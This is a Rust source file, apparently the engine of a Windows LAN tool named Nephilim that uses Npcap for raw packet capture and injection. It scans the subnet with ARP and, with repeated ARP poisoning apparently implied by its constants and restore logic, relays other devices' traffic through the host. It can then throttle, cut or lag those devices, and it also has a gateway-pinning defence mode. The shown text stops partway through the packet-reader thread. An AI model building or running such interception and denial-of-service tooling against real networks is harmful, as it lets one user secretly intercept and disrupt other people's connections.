//! The Nephilim engine.
//!
//! Core orchestration subsystem managing:
//! - Local adapter enumeration and active interface binding
//! - Continuous ARP subnet scanning and host discovery
//! - Real-time packet capture, Layer-2 filtering, and packet relay
//! - Token-bucket traffic shaping, rate limiting, and lag injection
//! - Gateway defense with proactive static neighbour table pinning
//!
//! Operates directly via NPF/WinPcap kernel-level packet capture and injection.

use parking_lot::Mutex;
use std::collections::{HashMap, HashSet, VecDeque};
use std::net::Ipv4Addr;
use std::os::windows::process::CommandExt;
use std::process::Command;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use crate::adapter::{self, Adapter};
use crate::net::{self, Mac};
use crate::pcap::{self, Capture, NextFrame};
use crate::resolver;
use crate::{oui, store};

const CREATE_NO_WINDOW: u32 = 0x0800_0000;

pub const SCAN_BATCH: usize = 30; // 30 addresses probed per scanning tick
pub const MAX_LAG_QUEUE: usize = 4096;
const POISON_INTERVAL: Duration = Duration::from_millis(900);
const READER_TIMEOUT_MS: i32 = 50;
const PACER_ACTIVE_POLL: Duration = Duration::from_millis(2);
const PACER_IDLE_POLL: Duration = Duration::from_millis(20);
const CANCEL_POLL_SLICE: Duration = Duration::from_millis(25);
const DEFEND_LOG_COOLDOWN: Duration = Duration::from_secs(10);

// ---------------------------------------------------------------------------
// Public view models (serialized straight to the UI)
// ---------------------------------------------------------------------------

#[derive(Clone, serde::Serialize)]
pub struct Host {
    pub ip: String,
    pub mac: String,
    pub hostname: String,
    pub vendor: String,
    pub kind: String,
    pub online: bool,
    pub last_seen_ms: u64,
    pub is_gateway: bool,
    pub is_self: bool,
    pub rtt_ms: u32,
    pub cut: bool,
    pub speed: u8,
    pub lag_in: u32,
    pub lag_out: u32,
}

#[derive(Clone, serde::Serialize)]
pub struct EngineStatus {
    pub running: bool,
    pub adapter: Option<Adapter>,
    pub gateway_ip: String,
    pub gateway_mac: String,
    pub self_mac: String,
    pub self_ip: String,
    pub host_count: usize,
    pub target_count: usize,
    pub lock_new: bool,
    pub defend: bool,
    pub rx_packets: u64,
    pub tx_packets: u64,
    pub dropped_packets: u64,
    pub throughput_bps: u64,
    pub oui_entries: usize,
    pub error: String,
}

// ---------------------------------------------------------------------------
// Shaper
// ---------------------------------------------------------------------------

/// Token-bucket rate limiter plus directional lag queue for per-host traffic governance.
/// `speed` is a percentage of the adapter's link rate.
struct Shaper {
    speed: u8,
    lag_in_ms: u32,
    lag_out_ms: u32,
    tokens_in: f64,
    tokens_out: f64,
    last_tick: Instant,
    queue_in: VecDeque<(Vec<u8>, Instant)>,
    queue_out: VecDeque<(Vec<u8>, Instant)>,
}

impl Shaper {
    fn new_with_speed(speed: u8, link_bps: u64, now: Instant) -> Self {
        let speed = speed.min(100);
        let initial = Self::burst_cap(link_bps, speed);
        Shaper {
            speed,
            lag_in_ms: 0,
            lag_out_ms: 0,
            tokens_in: initial,
            tokens_out: initial,
            last_tick: now,
            queue_in: VecDeque::new(),
            queue_out: VecDeque::new(),
        }
    }

    fn burst_cap(link_bps: u64, speed: u8) -> f64 {
        if speed == 0 {
            return 0.0;
        }
        let bytes_per_sec = (link_bps as f64 / 8.0) * (speed as f64 / 100.0);
        // Allow at most one 100 ms burst, minimum 2048 B so one MTU frame fits.
        (bytes_per_sec * 0.1).max(2048.0)
    }

    fn set_speed(&mut self, speed: u8, link_bps: u64, now: Instant) {
        self.speed = speed.min(100);
        let initial = Self::burst_cap(link_bps, self.speed);
        self.tokens_in = initial;
        self.tokens_out = initial;
        self.last_tick = now;
        // Cutting a host immediately discards any pending delayed frames.
        if self.speed == 0 {
            self.queue_in.clear();
            self.queue_out.clear();
        }
    }

    fn refill_at(&mut self, link_bps: u64, now: Instant) {
        let dt = now.saturating_duration_since(self.last_tick).as_secs_f64();
        self.last_tick = now;

        if self.speed == 0 {
            self.tokens_in = 0.0;
            self.tokens_out = 0.0;
            return;
        }

        let bytes_per_sec = (link_bps as f64 / 8.0) * (self.speed as f64 / 100.0);
        let credit = bytes_per_sec * dt;
        let cap = Self::burst_cap(link_bps, self.speed);

        self.tokens_in = (self.tokens_in + credit).min(cap);
        self.tokens_out = (self.tokens_out + credit).min(cap);
    }

    fn admit(&mut self, len: usize, inbound: bool) -> bool {
        if self.speed == 0 {
            return false;
        }
        let bucket = if inbound {
            &mut self.tokens_in
        } else {
            &mut self.tokens_out
        };
        if *bucket >= len as f64 {
            *bucket -= len as f64;
            true
        } else {
            false
        }
    }

    fn drain_queued_frames(&mut self) -> Vec<Vec<u8>> {
        let mut frames = Vec::with_capacity(self.queue_in.len() + self.queue_out.len());
        while let Some((f, _)) = self.queue_in.pop_front() {
            frames.push(f);
        }
        while let Some((f, _)) = self.queue_out.pop_front() {
            frames.push(f);
        }
        frames
    }
}

/// Per-target control state.
struct Target {
    ip: String,
    ip_addr: Ipv4Addr,
    mac_bytes: Mac,
    shaper: Shaper,
    active: bool,
}

#[derive(Debug, PartialEq, Eq)]
enum RouteAction {
    Ignore,
    Drop,
    SendNow { dst_mac: Mac, src_mac: Mac },
    Queued { overflow_dropped: u64 },
}

enum TargetTransition {
    Activated,
    Updated,
    Deactivated {
        target: Target,
        queued_frames: Vec<Vec<u8>>,
    },
    Unchanged,
}

struct TargetMutation {
    canonical_mac: String,
    host_ip: String,
    detail: String,
    transition: TargetTransition,
}

struct Session {
    id: u64,
    cancel: Arc<AtomicBool>,
    capture: Arc<Capture>,
    handles: Vec<thread::JoinHandle<()>>,
}

// ---------------------------------------------------------------------------
// Engine
// ---------------------------------------------------------------------------

pub struct Engine {
    /// Strict lock hierarchy (never invert):
    /// `lifecycle_lock` -> `control_lock` -> `session` -> `inner` -> `Capture::op_lock`.
    /// Background workers NEVER acquire `lifecycle_lock` or `control_lock`.
    lifecycle_lock: Mutex<()>,
    control_lock: Mutex<()>,
    session: Mutex<Option<Session>>,
    inner: Mutex<Inner>,
    rescan_in_flight: AtomicBool,
    rx: AtomicU64,
    tx: AtomicU64,
    dropped: AtomicU64,
}

struct Inner {
    session_id: u64,
    adapter: Option<Adapter>,
    adapters: Vec<Adapter>,
    hosts: HashMap<String, Host>,
    targets: HashMap<String, Target>,
    self_mac: Mac,
    self_ip: Ipv4Addr,
    gateway_ip: Ipv4Addr,
    gateway_mac: Mac,
    gateway_mac_known: bool,
    lock_new: bool,
    defend: bool,
    /// Tracks any currently pinned Windows static neighbor (`if_index`, `gw_ip`)
    /// so teardown or fatal capture errors never leak stale OS ARP entries.
    pinned_neighbor: Option<(u32, String)>,
    scan_cursor: u32,
    scan_active: bool,
    link_bps: u64,
    error: String,
    started_at: Option<Instant>,
    known_before_lock: HashSet<String>,
    bytes_window: u64,
    window_start: Instant,
    throughput: u64,
    /// Next background reverse-DNS sweep.
    next_name_sweep: Instant,
    /// Servers for PTR queries, best first.
    dns_servers: Vec<Ipv4Addr>,
    /// Rate-limit defender alert log entries per source MAC.
    defend_log_times: HashMap<String, Instant>,
}

impl Inner {
    fn new_empty() -> Self {
        Inner {
            session_id: 0,
            adapter: None,
            adapters: Vec::new(),
            hosts: HashMap::new(),
            targets: HashMap::new(),
            self_mac: [0u8; 6],
            self_ip: Ipv4Addr::UNSPECIFIED,
            gateway_ip: Ipv4Addr::UNSPECIFIED,
            gateway_mac: [0u8; 6],
            gateway_mac_known: false,
            lock_new: false,
            defend: false,
            pinned_neighbor: None,
            scan_cursor: 1,
            scan_active: false,
            link_bps: 100_000_000,
            error: String::new(),
            started_at: None,
            known_before_lock: HashSet::new(),
            bytes_window: 0,
            window_start: Instant::now(),
            throughput: 0,
            next_name_sweep: Instant::now(),
            dns_servers: Vec::new(),
            defend_log_times: HashMap::new(),
        }
    }

    fn prefix(&self) -> u8 {
        self.adapter.as_ref().map(|a| a.prefix).unwrap_or(24)
    }

    fn subnet_broadcast(&self) -> Ipv4Addr {
        if self.self_ip.is_unspecified() {
            return Ipv4Addr::BROADCAST;
        }
        net::subnet_broadcast(self.self_ip, self.prefix())
    }

    fn on_same_subnet(&self, ip: Ipv4Addr) -> bool {
        if self.self_ip.is_unspecified() {
            return false;
        }
        let prefix = self.prefix().min(32);
        let mask = if prefix == 0 {
            0u32
        } else {
            u32::MAX << (32 - prefix as u32)
        };
        (u32::from(self.self_ip) & mask) == (u32::from(ip) & mask)
    }

    fn resolve_peer_mac(&self, dst_ip: Ipv4Addr) -> Option<Mac> {
        if dst_ip == self.gateway_ip || dst_ip == self.self_ip || !self.on_same_subnet(dst_ip) {
            return None;
        }
        let dst_str = dst_ip.to_string();
        self.hosts
            .values()
            .find(|h| h.online && !h.is_self && !h.is_gateway && h.ip == dst_str)
            .and_then(|h| net::parse_mac(&h.mac))
            .filter(|m| !net::is_zero(m) && *m != self.self_mac)
    }

    fn decide_route(
        &mut self,
        frame: &[u8],
        eth: &net::EthView,
        ip: &net::IpView,
        now: Instant,
    ) -> RouteAction {
        if self.targets.is_empty() {
            return RouteAction::Ignore;
        }
        // Only forward unicast frames addressed directly to this machine's MAC.
        // Broadcast/multicast L2 frames (DHCP, mDNS, SSDP) must never be rewritten
        // into unicast packets toward the gateway.
        if eth.dst != self.self_mac || net::is_group(&eth.dst) {
            return RouteAction::Ignore;
        }
        // Never hijack traffic sent to or from our own host IP, or IP broadcast/multicast.
        if ip.dst == self.self_ip
            || ip.src == self.self_ip
            || ip.dst.is_broadcast()
            || ip.dst.is_multicast()
            || ip.dst == self.subnet_broadcast()
        {
            return RouteAction::Ignore;
        }

        let link_bps = self.link_bps;
        let self_mac = self.self_mac;
        let gw_mac = self.gateway_mac;
        let gw_known = self.gateway_mac_known;

        // 1. Outbound path: managed host -> gateway (or known local LAN peer).
        let outbound_key = self
            .targets
            .iter()
            .find(|(_, t)| t.active && t.mac_bytes == eth.src)
            .map(|(k, _)| k.clone());

        if let Some(key) = outbound_key {
            let dst_mac = if let Some(peer) = self.resolve_peer_mac(ip.dst) {
                peer
            } else if gw_known {
                gw_mac
            } else {
                return RouteAction::Drop;
            };

            let Some(target) = self.targets.get_mut(&key) else {
                return RouteAction::Ignore;
            };
            target.shaper.refill_at(link_bps, now);
            if !target.shaper.admit(frame.len(), false) {
                return RouteAction::Drop;
            }
            if target.shaper.lag_out_ms > 0 {
                let mut out = frame.to_vec();
                net::rewrite_eth(&mut out, dst_mac, self_mac);
                let deadline = now + Duration::from_millis(target.shaper.lag_out_ms as u64);
                target.shaper.queue_out.push_back((out, deadline));
                let mut overflow = 0u64;
                while target.shaper.queue_out.len() > MAX_LAG_QUEUE {
                    target.shaper.queue_out.pop_front();
                    overflow += 1;
                }
                return RouteAction::Queued {
                    overflow_dropped: overflow,
                };
            }
            return RouteAction::SendNow {
                dst_mac,
                src_mac: self_mac,
            };
        }

        // 2. Inbound path: gateway (or LAN peer) -> managed host.
        let inbound_key = self
            .targets
            .iter()
            .find(|(_, t)| t.active && t.ip_addr == ip.dst && t.mac_bytes != eth.src)
            .map(|(k, _)| k.clone());

        if let Some(key) = inbound_key {
            let Some(target) = self.targets.get_mut(&key) else {
                return RouteAction::Ignore;
            };
            target.shaper.refill_at(link_bps, now);
            if !target.shaper.admit(frame.len(), true) {
                return RouteAction::Drop;
            }
            let dst_mac = target.mac_bytes;
            if target.shaper.lag_in_ms > 0 {
                let mut out = frame.to_vec();
                net::rewrite_eth(&mut out, dst_mac, self_mac);
                let deadline = now + Duration::from_millis(target.shaper.lag_in_ms as u64);
                target.shaper.queue_in.push_back((out, deadline));
                let mut overflow = 0u64;
                while target.shaper.queue_in.len() > MAX_LAG_QUEUE {
                    target.shaper.queue_in.pop_front();
                    overflow += 1;
                }
                return RouteAction::Queued {
                    overflow_dropped: overflow,
                };
            }
            return RouteAction::SendNow {
                dst_mac,
                src_mac: self_mac,
            };
        }

        RouteAction::Ignore
    }

    fn normalize_host(&self, mac: &str) -> Result<(String, Mac, Host), String> {
        let parsed = net::parse_mac(mac).ok_or_else(|| format!("Invalid MAC address {mac}"))?;
        let canonical = net::mac_to_string(&parsed);
        let host = self
            .hosts
            .get(&canonical)
            .cloned()
            .ok_or_else(|| format!("Unknown device {canonical}"))?;
        if host.is_gateway {
            return Err("Refusing to modify the gateway".into());
        }
        if host.is_self {
            return Err("Refusing to modify this device".into());
        }
        Ok((canonical, parsed, host))
    }

    fn apply_speed_change(
        &mut self,
        mac: &str,
        speed: u8,
        now: Instant,
    ) -> Result<TargetMutation, String> {
        let speed = speed.min(100);
        let (canonical, mac_bytes, host) = self.normalize_host(mac)?;
        let link_bps = self.link_bps;
        let ip_addr = host.ip.parse::<Ipv4Addr>().unwrap_or(Ipv4Addr::UNSPECIFIED);

        let transition = match self.targets.get_mut(&canonical) {
            Some(t) => {
                let was_active = t.active;
                t.shaper.set_speed(speed, link_bps, now);
                t.ip = host.ip.clone();
                t.ip_addr = ip_addr;
                t.mac_bytes = mac_bytes;
                let now_active =
                    speed < 100 || t.shaper.lag_in_ms > 0 || t.shaper.lag_out_ms > 0;
                t.active = now_active;
                if !now_active {
                    let mut removed = self.targets.remove(&canonical).unwrap();
                    let queued_frames = removed.shaper.drain_queued_frames();
                    if was_active {
                        TargetTransition::Deactivated {
                            target: removed,
                            queued_frames,
                        }
                    } else {
                        TargetTransition::Unchanged
                    }
                } else if !was_active {
                    TargetTransition::Activated
                } else {
                    TargetTransition::Updated
                }
            }
            None => {
                if speed < 100 {
                    let shaper = Shaper::new_with_speed(speed, link_bps, now);
                    self.targets.insert(
                        canonical.clone(),
                        Target {
                            ip: host.ip.clone(),
                            ip_addr,
                            mac_bytes,
                            shaper,
                            active: true,
                        },
                    );
                    TargetTransition::Activated
                } else {
                    TargetTransition::Unchanged
                }
            }
        };

        Ok(TargetMutation {
            canonical_mac: canonical,
            host_ip: host.ip,
            detail: format!("{speed}%"),
            transition,
        })
    }

    fn apply_lag_change(
        &mut self,
        mac: &str,
        inbound: Option<u32>,
        outbound: Option<u32>,
        now: Instant,
    ) -> Result<TargetMutation, String> {
        let (canonical, mac_bytes, host) = self.normalize_host(mac)?;
        let link_bps = self.link_bps;
        let ip_addr = host.ip.parse::<Ipv4Addr>().unwrap_or(Ipv4Addr::UNSPECIFIED);

        let was_active = self.targets.get(&canonical).is_some_and(|t| t.active);
        let entry = self
            .targets
            .entry(canonical.clone())
            .or_insert_with(|| Target {
                ip: host.ip.clone(),
                ip_addr,
                mac_bytes,
                shaper: Shaper::new_with_speed(100, link_bps, now),
                active: false,
            });
        entry.ip = host.ip.clone();
        entry.ip_addr = ip_addr;
        entry.mac_bytes = mac_bytes;
        if let Some(v) = inbound {
            let clamped = v.min(5000);
            entry.shaper.lag_in_ms = clamped;
            let cap_deadline = now + Duration::from_millis(clamped as u64);
            for (_, deadline) in &mut entry.shaper.queue_in {
                if *deadline > cap_deadline {
                    *deadline = cap_deadline;
                }
            }
        }
        if let Some(v) = outbound {
            let clamped = v.min(5000);
            entry.shaper.lag_out_ms = clamped;
            let cap_deadline = now + Duration::from_millis(clamped as u64);
            for (_, deadline) in &mut entry.shaper.queue_out {
                if *deadline > cap_deadline {
                    *deadline = cap_deadline;
                }
            }
        }
        let lag_in = entry.shaper.lag_in_ms;
        let lag_out = entry.shaper.lag_out_ms;
        let now_active = entry.shaper.speed < 100 || lag_in > 0 || lag_out > 0;
        entry.active = now_active;

        let transition = if !now_active {
            let mut removed = self.targets.remove(&canonical).unwrap();
            let queued_frames = removed.shaper.drain_queued_frames();
            if was_active {
                TargetTransition::Deactivated {
                    target: removed,
                    queued_frames,
                }
            } else {
                TargetTransition::Unchanged
            }
        } else if !was_active {
            TargetTransition::Activated
        } else {
            TargetTransition::Updated
        };

        Ok(TargetMutation {
            canonical_mac: canonical,
            host_ip: host.ip,
            detail: format!("in={lag_in}ms out={lag_out}ms"),
            transition,
        })
    }

    fn has_queued_lag_frames(&self) -> bool {
        self.targets
            .values()
            .any(|t| !t.shaper.queue_in.is_empty() || !t.shaper.queue_out.is_empty())
    }
}

pub(crate) fn scan_batch_ips(
    self_ip: Ipv4Addr,
    prefix: u8,
    start_cursor: u32,
    batch_size: usize,
) -> (Vec<Ipv4Addr>, u32) {
    if self_ip.is_unspecified() || prefix >= 31 {
        return (Vec::new(), 1);
    }
    let host_bits = 32u32.saturating_sub(prefix as u32).min(16);
    let host_count = 1u32 << host_bits;
    if host_count <= 2 {
        return (Vec::new(), 1);
    }
    let usable_count = host_count - 2; // excludes network (0) and broadcast (host_count - 1)
    let network = u32::from(self_ip) & !(host_count - 1);
    let steps = (batch_size as u32).min(usable_count);
    let start_offset = start_cursor.saturating_sub(1) % usable_count;

    let mut ips = Vec::with_capacity(steps as usize);
    for i in 0..steps {
        let host = ((start_offset + i) % usable_count) + 1;
        let ip = Ipv4Addr::from(network | host);
        if ip != self_ip {
            ips.push(ip);
        }
    }
    let next_cursor = ((start_offset + steps) % usable_count) + 1;
    (ips, next_cursor)
}

fn is_valid_host_ip(ip: &str) -> bool {
    ip.trim()
        .parse::<Ipv4Addr>()
        .is_ok_and(|v4| !v4.is_unspecified() && !v4.is_loopback() && !v4.is_broadcast() && !v4.is_multicast())
}

fn sleep_interruptible(total: Duration, cancel: &AtomicBool) -> bool {
    let deadline = Instant::now() + total;
    while !cancel.load(Ordering::Relaxed) {
        let Some(remaining) = deadline.checked_duration_since(Instant::now()) else {
            return true;
        };
        thread::sleep(remaining.min(CANCEL_POLL_SLICE));
    }
    false
}

impl Engine {
    pub fn new() -> Arc<Engine> {
        Arc::new(Engine {
            lifecycle_lock: Mutex::new(()),
            control_lock: Mutex::new(()),
            session: Mutex::new(None),
            inner: Mutex::new(Inner::new_empty()),
            rescan_in_flight: AtomicBool::new(false),
            rx: AtomicU64::new(0),
            tx: AtomicU64::new(0),
            dropped: AtomicU64::new(0),
        })
    }

    // -- adapter discovery ---------------------------------------------------

    pub fn refresh_adapters(&self) -> Vec<Adapter> {
        let devices = match pcap::api() {
            Ok(api) => api
                .list_devices()
                .unwrap_or_default()
                .into_iter()
                .map(|d| (d.name, d.description))
                .collect::<Vec<_>>(),
            Err(e) => {
                self.inner.lock().error = e;
                Vec::new()
            }
        };

        let adapters = adapter::enumerate(&devices);
        self.inner.lock().adapters = adapters.clone();
        adapters
    }

    pub fn adapters(&self) -> Vec<Adapter> {
        let cached = self.inner.lock().adapters.clone();
        if cached.is_empty() {
            self.refresh_adapters()
        } else {
            cached
        }
    }

    fn select_adapter(&self, pcap_name: &str) -> Result<Adapter, String> {
        let mut adapters = self.adapters();
        let wanted = pcap_name.trim();
        let mut found = if wanted.is_empty() {
            adapters.iter().find(|a| !a.pcap_name.is_empty()).cloned()
        } else {
            adapters.iter().find(|a| a.pcap_name == wanted).cloned()
        };

        if found.is_none() {
            adapters = self.refresh_adapters();
            found = if wanted.is_empty() {
                adapters.iter().find(|a| !a.pcap_name.is_empty()).cloned()
            } else {
                adapters.iter().find(|a| a.pcap_name == wanted).cloned()
            };
        }

        let adapter = found.ok_or_else(|| {
            if wanted.is_empty() {
                "No capturable IPv4 adapter found. Connect to a network and ensure Npcap is installed.".to_string()
            } else {
                format!("Adapter not found: {wanted}")
            }
        })?;

        if adapter.pcap_name.is_empty() {
            return Err(format!(
                "Npcap capture handle unavailable for {}. Ensure Npcap is installed.",
                adapter.description
            ));
        }
        Ok(adapter)
    }

    /// Binds the engine to an adapter and opens the capture handle.
    pub fn attach(self: &Arc<Self>, pcap_name: &str) -> Result<(), String> {
        let _lifecycle = self.lifecycle_lock.lock();

        // Validate requested adapter before tearing down any currently active session.
        let adapter = self.select_adapter(pcap_name)?;
        let api = pcap::api()?;

        self.detach_locked();

        let cap = api.open(&adapter.pcap_name, 65535, true, READER_TIMEOUT_MS)?;

        // Every frame we craft assumes an Ethernet link. On a non-Ethernet
        // adapter the header offsets would silently corrupt traffic.
        if cap.datalink() != pcap::DLT_EN10MB {
            return Err(format!(
                "{} is not an Ethernet link (datalink {}). Connect over Wi-Fi or Ethernet.",
                adapter.description,
                cap.datalink()
            ));
        }

        // Keep ARP + all IPv4 so the forwarder sees everything. Older drivers
        // (WinPcap 4.1 on Wi-Fi) reject filters outright; unfiltered capture is
        // slower but correct, so a rejected filter only downgrades, never fails.
        let mut error_note = match cap.install_filter("arp or (ip and (udp or tcp or icmp))") {
            Ok(()) => String::new(),
            Err(e) => format!("Adapter filter unavailable ({e}); capturing unfiltered."),
        };

        let self_mac = net::parse_mac(&adapter.mac).unwrap_or([0u8; 6]);
        let self_ip: Ipv4Addr = adapter.ip.parse().unwrap_or(Ipv4Addr::UNSPECIFIED);
        let gw_ip: Ipv4Addr = adapter.gateway.parse().unwrap_or(Ipv4Addr::UNSPECIFIED);

        // Resolve the gateway MAC: prefer the OS cache, fall back to our own probe.
        let gw_mac = if gw_ip.is_unspecified() {
            None
        } else {
            adapter::gateway_mac(&adapter.gateway)
                .or_else(|| adapter::resolve_mac_via_ping(&adapter.gateway))
        };

        let (session_id, want_defend) = {
            let mut inner = self.inner.lock();
            inner.session_id = inner.session_id.wrapping_add(1).max(1);
            inner.adapter = Some(adapter.clone());
            inner.self_mac = self_mac;
            inner.self_ip = self_ip;
            inner.gateway_ip = gw_ip;
            if let Some(m) = gw_mac {
                inner.gateway_mac = m;
                inner.gateway_mac_known = true;
            } else {
                inner.gateway_mac = [0u8; 6];
                inner.gateway_mac_known = false;
            }
            inner.hosts.clear();
            inner.targets.clear();
            inner.known_before_lock.clear();
            inner.defend_log_times.clear();
            inner.pinned_neighbor = None;
            inner.scan_cursor = 1;
            inner.scan_active = false;
            inner.link_bps = adapter.link_speed_bps;
            inner.bytes_window = 0;
            inner.window_start = Instant::now();
            inner.throughput = 0;
            inner.started_at = Some(Instant::now());
            inner.dns_servers.clear();
            inner.next_name_sweep = Instant::now();
            (inner.session_id, inner.defend)
        };

        // If gateway protection was enabled, re-pin the new gateway mapping.
        if want_defend {
            if let Some(m) = gw_mac {
                let gw_mac_str = net::mac_to_string(&m);
                match adapter::set_static_neighbor(adapter.if_index, &adapter.gateway, &gw_mac_str)
                {
                    Ok(()) => {
                        self.inner.lock().pinned_neighbor =
                            Some((adapter.if_index, adapter.gateway.clone()));
                    }
                    Err(e) => {
                        let mut inner = self.inner.lock();
                        inner.defend = false;
                        if error_note.is_empty() {
                            error_note = format!("Gateway protection disabled: {e}");
                        }
                    }
                }
            } else {
                self.inner.lock().defend = false;
            }
        }
        self.inner.lock().error = error_note;

        self.rx.store(0, Ordering::Relaxed);
        self.tx.store(0, Ordering::Relaxed);
        self.dropped.store(0, Ordering::Relaxed);

        let arc_cap = Arc::new(cap);
        let cancel = Arc::new(AtomicBool::new(false));

        self.seed_self_and_gateway();

        let handles = vec![
            self.spawn_reader(Arc::clone(&arc_cap), Arc::clone(&cancel), session_id),
            self.spawn_pacer(Arc::clone(&arc_cap), Arc::clone(&cancel)),
            self.spawn_maintainer(Arc::clone(&arc_cap), Arc::clone(&cancel)),
            self.spawn_scanner(Arc::clone(&arc_cap), Arc::clone(&cancel), session_id),
        ];

        *self.session.lock() = Some(Session {
            id: session_id,
            cancel,
            capture: arc_cap,
            handles,
        });

        store::log_event("attach", "", &adapter.ip, &adapter.description);
        Ok(())
    }

    fn seed_self_and_gateway(&self) {
        let mut inner = self.inner.lock();
        if inner.self_mac != [0u8; 6] {
            let ip = inner.self_ip.to_string();
            let mac = net::mac_to_string(&inner.self_mac);
            let vendor = oui::vendor_for_oui(&net::oui_key(&inner.self_mac))
                .unwrap_or("This device")
                .to_string();
            inner.hosts.insert(
                mac.clone(),
                Host {
                    ip,
                    mac: mac.clone(),
                    hostname: local_hostname(),
                    vendor,
                    kind: "computer".into(),
                    online: true,
                    last_seen_ms: now_ms(),
                    is_gateway: false,
                    is_self: true,
                    rtt_ms: 0,
                    cut: false,
                    speed: 100,
                    lag_in: 0,
                    lag_out: 0,
                },
            );
        }

        if inner.gateway_mac_known {
            let ip = inner.gateway_ip.to_string();
            let mac = net::mac_to_string(&inner.gateway_mac);
            let vendor = oui::vendor_for_oui(&net::oui_key(&inner.gateway_mac))
                .unwrap_or("Gateway")
                .to_string();
            inner.hosts.insert(
                mac.clone(),
                Host {
                    ip,
                    mac: mac.clone(),
                    hostname: "Gateway".into(),
                    vendor,
                    kind: "router".into(),
                    online: true,
                    last_seen_ms: now_ms(),
                    is_gateway: true,
                    is_self: false,
                    rtt_ms: 1,
                    cut: false,
                    speed: 100,
                    lag_in: 0,
                    lag_out: 0,
                },
            );
        }
    }

    pub fn detach(&self) {
        let _lifecycle = self.lifecycle_lock.lock();
        self.detach_locked();
    }

    /// Non-blocking best-effort teardown safe to call from a panic hook even if
    /// the panicking thread is a session worker or holds engine locks.
    #[allow(dead_code)]
    pub fn emergency_detach(&self) {
        let Some(mut sess_guard) = self.session.try_lock() else {
            return;
        };
        let sess = sess_guard.take();
        drop(sess_guard);

        let snapshot = self.inner.try_lock().map(|mut inner| {
            let gw_ip = inner.gateway_ip;
            let gw_mac = inner.gateway_mac;
            let gw_known = inner.gateway_mac_known;
            let targets: Vec<(String, String)> = inner
                .targets
                .iter()
                .filter(|(_, t)| t.active)
                .map(|(mac, t)| (t.ip.clone(), mac.clone()))
                .collect();
            let pinned = inner.pinned_neighbor.take();
            (gw_ip, gw_mac, gw_known, targets, pinned)
        });

        if let Some(sess) = sess {
            sess.cancel.store(true, Ordering::SeqCst);
            sess.capture.mark_closing();

            if let Some((gw_ip, gw_mac, gw_known, targets, _)) = snapshot.as_ref() {
                if *gw_known {
                    for (ip, mac) in targets {
                        let Some(vmac) = net::parse_mac(mac) else {
                            continue;
                        };
                        let Ok(vip) = ip.parse::<Ipv4Addr>() else {
                            continue;
                        };
                        for _ in 0..3 {
                            let _ = sess.capture.try_send(&net::arp_restore(
                                *gw_mac, *gw_ip, vmac, vip,
                            ));
                            let _ = sess.capture.try_send(&net::arp_restore(
                                vmac, vip, *gw_mac, *gw_ip,
                            ));
                        }
                    }
                }
            }
            // Deliberately do NOT join handles here: the panicking thread may be
            // one of `sess.handles`, and joining self would deadlock permanently.
            drop(sess.handles);
            drop(sess.capture);
        }

        if let Some((_, _, _, _, Some((if_index, gw_ip)))) = snapshot {
            let _ = adapter::clear_static_neighbor(if_index, &gw_ip);
        }
    }

    fn detach_locked(&self) {
        let session = self.session.lock().take();

        if let Some(sess) = session {
            // 1. Signal every worker thread to exit and wake up pcap_next_ex immediately.
            sess.cancel.store(true, Ordering::SeqCst);
            sess.capture.mark_closing();

            // 2. Join all worker threads BEFORE acquiring `control_lock` or restoring
            //    neighbor tables so no worker can send another frame after restoration.
            for handle in sess.handles {
                let _ = handle.join();
            }

            // 3. Serialize with any in-flight IPC control call, flush queued frames,
            //    and restore normal gateway routes on the live handle.
            let _ctrl = self.control_lock.lock();
            self.restore_all_with(&sess.capture);
            let pinned = self.reset_inner_state_locked(true);
            drop(_ctrl);

            if let Some((if_index, gw_ip)) = pinned {
                let _ = adapter::clear_static_neighbor(if_index, &gw_ip);
            }
            drop(sess.capture);
        } else {
            let _ctrl = self.control_lock.lock();
            let had_adapter = self.inner.lock().adapter.is_some();
            let pinned = self.reset_inner_state_locked(had_adapter);
            drop(_ctrl);

            if let Some((if_index, gw_ip)) = pinned {
                let _ = adapter::clear_static_neighbor(if_index, &gw_ip);
            }
        }
    }

    fn reset_inner_state_locked(&self, clear_error: bool) -> Option<(u32, String)> {
        let pinned = {
            let mut inner = self.inner.lock();
            inner.session_id = inner.session_id.wrapping_add(1);
            inner.adapter = None;
            inner.hosts.clear();
            inner.targets.clear();
            inner.known_before_lock.clear();
            inner.defend_log_times.clear();
            inner.self_mac = [0u8; 6];
            inner.self_ip = Ipv4Addr::UNSPECIFIED;
            inner.gateway_ip = Ipv4Addr::UNSPECIFIED;
            inner.gateway_mac = [0u8; 6];
            inner.gateway_mac_known = false;
            inner.dns_servers.clear();
            inner.scan_cursor = 1;
            inner.scan_active = false;
            inner.started_at = None;
            inner.bytes_window = 0;
            inner.throughput = 0;
            inner.window_start = Instant::now();
            if clear_error {
                inner.error.clear();
            }
            inner.pinned_neighbor.take()
        };
        self.rx.store(0, Ordering::Relaxed);
        self.tx.store(0, Ordering::Relaxed);
        self.dropped.store(0, Ordering::Relaxed);
        pinned
    }

    pub fn is_attached(&self) -> bool {
        self.session
            .lock()
            .as_ref()
            .is_some_and(|s| !s.cancel.load(Ordering::Relaxed))
    }

    fn active_capture(&self) -> Option<Arc<Capture>> {
        self.session
            .lock()
            .as_ref()
            .filter(|s| !s.cancel.load(Ordering::Relaxed))
            .map(|s| Arc::clone(&s.capture))
    }

    fn active_session_handle(&self) -> Option<(u64, Arc<Capture>, Arc<AtomicBool>)> {
        self.session
            .lock()
            .as_ref()
            .filter(|s| !s.cancel.load(Ordering::Relaxed))
            .map(|s| (s.id, Arc::clone(&s.capture), Arc::clone(&s.cancel)))
    }

    // -- background threads --------------------------------------------------

    fn spawn_reader(
        self: &Arc<Self>,
        cap: Arc<Capture>,
        cancel: Arc<AtomicBool>,
        session_id: u64,
    ) -> thread::JoinHandle<()> {
        let engine = Arc::clone(self);
        thread::spawn(move || {
            let mut seen: u64 = 0;
            let mut last_kernel_drop: u32 = 0;
            while !cancel.load(Ordering::Relaxed) {
                match cap.next_frame() {
                    NextFrame::Packet(frame) => {
                        engine.handle_frame(&frame, &cap);
                        seen += 1;
                        if seen % 250 == 0 {
                            if let Some(st) = cap.stats() {
                                let delta = st.ps_drop.saturating_sub(last_kernel_drop);
                                last_kernel_drop = st.ps_drop;
                                if delta > 0 {
                                    engine.dropped.fetch_add(delta as u64, Ordering::Relaxed);
                                }
                            }
                        }
                    }
                    NextFrame::Timeout => {}
                    NextFrame::Closed => break,
                    NextFrame::Error(msg) => {
                        cancel.store(true, Ordering::SeqCst);
